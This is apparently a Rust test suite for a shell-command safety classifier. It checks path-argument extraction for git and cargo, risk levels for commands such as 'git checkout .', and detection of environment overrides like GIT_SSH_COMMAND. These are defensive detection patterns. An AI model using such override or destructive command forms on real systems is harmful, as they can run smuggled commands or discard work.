        &["--namespace=ns", "status"][..],
        &["frobnicate", "-C", "/other"][..],
        &["cat-file", "-t", "HEAD"][..],
        &["merge", "--ff-only", "origin/main"][..],
    ] {
        assert!(
            path_args_of("git", argv).is_empty(),
            "{argv:?}: {:?}",
            path_args_of("git", argv)
        );
    }
}

#[test]
fn cargo_manifest_path_is_a_write_target() {
    assert_eq!(
        path_args_of("cargo", &["test", "--manifest-path", "/other/Cargo.toml"]),
        vec![write_path("/other/Cargo.toml")]
    );
    assert_eq!(
        path_args_of("cargo", &["build", "--manifest-path=/other/Cargo.toml"]),
        vec![write_path("/other/Cargo.toml")]
    );
    for argv in [
        &["--manifest-path", "/other/Cargo.toml", "test"][..],
        &["--manifest-path=/other/Cargo.toml", "test"][..],
        &["test"][..],
        &["--manifest-path"][..],
        &["-v"][..],
    ] {
        assert!(
            path_args_of("cargo", argv).is_empty(),
            "{argv:?}: {:?}",
            path_args_of("cargo", argv)
        );
    }
    assert_eq!(
        path_args_of(
            "cargo",
            &["--offline", "build", "--manifest-path", "Cargo.toml"]
        ),
        vec![write_path("Cargo.toml")]
    );
    assert_eq!(
        path_args_of(
            "cargo",
            &["--color", "always", "test", "--manifest-path", "x"]
        ),
        vec![write_path("x")]
    );
}

#[test]
fn cargo_global_options_publish_read_targets() {
    let cases: &[(&[&str], Vec<PathArg>)] = &[
        (&["-C", "/other", "check"], vec![read_path("/other")]),
        (&["-C/other", "check"], vec![read_path("/other")]),
        (&["-C=/other", "check"], vec![read_path("/other")]),
        (
            &["--offline", "-C", "/other", "build"],
            vec![read_path("/other")],
        ),
        (
            &[
                "-C",
                "/other",
                "check",
                "--manifest-path",
                "/other/Cargo.toml",
            ],
            vec![read_path("/other"), write_path("/other/Cargo.toml")],
        ),
        (&["-C", "build", "install"], vec![read_path("build")]),
    ];
    for (argv, expected) in cases {
        assert_eq!(path_args_of("cargo", argv), *expected, "{argv:?}");
    }
    for argv in [
        &["check", "-C", "/other"][..],
        &["--config", "/other/cfg.toml", "check"][..],
        &["--config=/other/cfg.toml", "check"][..],
        &["check", "--config", "/other/cfg.toml"][..],
        &["--frob", "-C", "/other", "check"][..],
        &["-C"][..],
        &["-C=", "check"][..],
    ] {
        assert!(
            path_args_of("cargo", argv).is_empty(),
            "{argv:?}: {:?}",
            path_args_of("cargo", argv)
        );
    }
}

#[test]
fn cargo_manifest_path_after_the_separator_is_not_a_target() {
    assert!(path_args_of("cargo", &["run", "--", "--manifest-path", "x"]).is_empty());
    assert_eq!(
        path_args_of(
            "cargo",
            &["test", "--manifest-path", "x", "--", "--manifest-path", "y"]
        ),
        vec![write_path("x")]
    );
    assert_eq!(
        path_args_of("cargo", &["-Zflag", "test", "--manifest-path", "x"]),
        vec![write_path("x")]
    );
    assert!(path_args_of("cargo", &["--manifest-path", "x", "test"]).is_empty());
    assert!(path_args_of("cargo", &["-Z", "check", "--manifest-path", "x"]).is_empty());
}

#[test]
fn git_and_cargo_extraction_keeps_classification() {
    let cases: &[(&str, &[&str], RiskLevel, &str)] = &[
        (
            "git",
            &["-C", "/other", "status"],
            RiskLevel::Safe,
            "shell.risk.read_only",
        ),
        (
            "git",
            &["--git-dir=/other/.git", "status"],
            RiskLevel::Safe,
            "shell.risk.read_only",
        ),
        (
            "git",
            &["--work-tree=/other", "diff"],
            RiskLevel::Safe,
            "shell.risk.read_only",
        ),
        (
            "git",
            &["-C", "/other", "checkout", "."],
            RiskLevel::Confirm,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["diff", "--no-index", "a", "b"],
            RiskLevel::Confirm,
            "shell.risk.exec_vehicle",
        ),
        (
            "cargo",
            &["test", "--manifest-path", "/other/Cargo.toml"],
            RiskLevel::Low,
            "shell.risk.bounded_write",
        ),
        (
            "cargo",
            &["--manifest-path", "/other/Cargo.toml", "test"],
            RiskLevel::Confirm,
            "shell.risk.package",
        ),
    ];
    for (program, argv, level, rule_id) in cases {
        let args: Vec<String> = argv.iter().map(|arg| (*arg).to_owned()).collect();
        let (got_level, findings) = classify_program(program, &args);
        assert_eq!(got_level, *level, "{program} {argv:?}");
        assert!(
            findings.iter().any(|finding| finding.rule_id == *rule_id),
            "{program} {argv:?}: {findings:?}"
        );
    }
}

#[test]
fn git_remote_word_and_bare_name() {
    let word = |args: &[&str]| {
        let owned: Vec<String> = args.iter().map(|arg| (*arg).to_owned()).collect();
        remote_word(&owned).map(str::to_owned)
    };
    for (args, expected) in [
        (&["fetch", "origin", "main"][..], Some("origin")),
        (&["fetch", "--depth", "1", "origin"][..], Some("origin")),
        (
            &["fetch", "--prune", "origin", "--tags"][..],
            Some("origin"),
        ),
        (&["fetch", "--", "origin", "main"][..], Some("origin")),
        (&["fetch", "origin", "main:tmp"][..], Some("origin")),
        (&["fetch"][..], None),
        (&["pull", "--rebase"][..], None),
        (&["status", "origin"][..], None),
    ] {
        assert_eq!(word(args).as_deref(), expected, "{args:?}");
    }
    for name in ["origin", "upstream-1", "a.b"] {
        assert!(bare_remote_name(name), "{name}");
    }
    for name in [
        "https://host/x",
        "git@host:x",
        "/abs/path",
        "./rel",
        "../sib",
        ".",
        "..",
        "origin:tmp",
        "main*",
        "$REMOTE",
        "",
        "-origin",
    ] {
        assert!(!bare_remote_name(name), "{name}");
    }
    assert!(command_mentions_env_override(
        "GIT_SSH_COMMAND=x git fetch origin"
    ));
    assert!(command_mentions_env_override(
        "GIT_CONFIG_COUNT=1 git fetch origin"
    ));
    assert!(!command_mentions_env_override("git fetch origin"));
}
